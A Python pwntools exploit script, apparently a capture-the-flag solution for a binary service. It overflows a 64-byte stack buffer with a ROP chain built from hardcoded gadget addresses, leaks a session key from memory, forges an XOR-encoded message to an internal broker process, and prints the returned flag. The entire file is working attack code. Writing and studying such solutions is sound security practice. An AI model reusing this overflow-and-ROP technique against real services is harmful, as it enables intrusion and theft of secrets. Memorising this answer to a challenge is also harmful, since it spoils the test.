#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"
context.log_level = "info"

READ_PLT    = 0x4011f0
WRITE_PLT   = 0x401190
STRLEN_PLT  = 0x4011b0
POP_RDI     = 0x401529
POP_RSI     = 0x401dd5
POP_RBX_RDX_WRITE = 0x401c31  # pop rbx; mov rdx, rax; jmp write@plt
NOTES       = 0x40a180
SESSION_KEY = 0x405060
OFF         = 0x48  # 64-byte buffer + 8-byte saved rbx

FD_IN, FD_OUT, FD_BROKER = 0, 1, 3

RELAY_LEN = 63

def xor_buf(data, key):
    k = key.to_bytes(4, "big")
    return bytes(b ^ k[i % 4] for i, b in enumerate(data))


def make_load_msg(handle, key):
    payload = p32(handle & 0xffffffff)
    hdr = bytes([0x03, 0x00, len(payload), 0x00])
    return xor_buf(hdr, key) + xor_buf(payload, key)


def main():
    if args.REMOTE:
        io = remote(args.HOST, int(args.PORT))
    else:
        io = process(["./.build/service"])

    io.recvuntil(b"sh> ")

    io.sendline(b"NOTE 0 " + b"A" * RELAY_LEN)
    io.recvuntil(b"sh> ")

    rop = b""

    # 1. strlen(notes[0]) → rax = 63
    rop += p64(POP_RDI) + p64(NOTES)
    rop += p64(STRLEN_PLT)

    # 2. rdx=63, write(stdout, SESSION_KEY, 63) — leaks key + BSS
    rop += p64(POP_RDI) + p64(FD_OUT)
    rop += p64(POP_RSI) + p64(SESSION_KEY)
    rop += p64(POP_RBX_RDX_WRITE) + p64(0)

    # 3. read(stdin, NOTES, 63) — player sends 8-byte LOAD message
    rop += p64(POP_RDI) + p64(FD_IN)
    rop += p64(POP_RSI) + p64(NOTES)
    rop += p64(READ_PLT)

    # 4. write(fd3, NOTES, 63) — send LOAD + padding to broker
    #    (broker processes first 8 as LOAD, garbage triggers recv_msg
    #    failure → broker exits cleanly after sending the response)
    rop += p64(POP_RDI) + p64(FD_BROKER)
    rop += p64(WRITE_PLT)

    # 5. read(fd3, NOTES, 63) — broker response (XOR'd header + flag)
    rop += p64(READ_PLT)

    # 6. write(stdout, NOTES, 63) — output response to player
    rop += p64(POP_RDI) + p64(FD_OUT)
    rop += p64(WRITE_PLT)

    log.info(f"ROP chain: {len(rop)} bytes ({len(rop)//8} qwords), "
             f"budget {255 - OFF}")

    payload = b"\x00" * OFF + rop
    assert len(payload) <= 255, f"payload too long: {len(payload)}"

    io.sendline(b"SUBMIT 255")
    io.recvuntil(b"GO\n")
    io.send(payload.ljust(255, b"\x00"))

    data = io.recvn(3 + RELAY_LEN, timeout=5)
    assert data[:3] == b"OK\n", f"expected OK\\n, got {data[:3]!r}"
    bss_leak = data[3:]
    key = u32(bss_leak[:4])
    log.info(f"leaked session_key: {key:#010x}")

    load_msg = make_load_msg(-4, key)
    log.info(f"LOAD msg ({len(load_msg)}B): {load_msg.hex()}")
    io.send(load_msg)

    resp_raw = io.recvn(RELAY_LEN, timeout=5)
    decoded = xor_buf(resp_raw, key)

    st = decoded[0]
    rlen = (decoded[1] << 8) | decoded[2]
    log.info(f"status: {st:#x}, payload len: {rlen}")

    if st != 0:
        log.error(f"broker returned error status {st:#x}")
        log.info(f"body: {decoded[4:4+rlen]}")
        io.close()
        return

    flag = decoded[4:4 + rlen]
    log.success(f"flag: {flag.decode(errors='replace')}")
    print(flag.decode(errors="replace"))

    io.close()


if __name__ == "__main__":
    main()
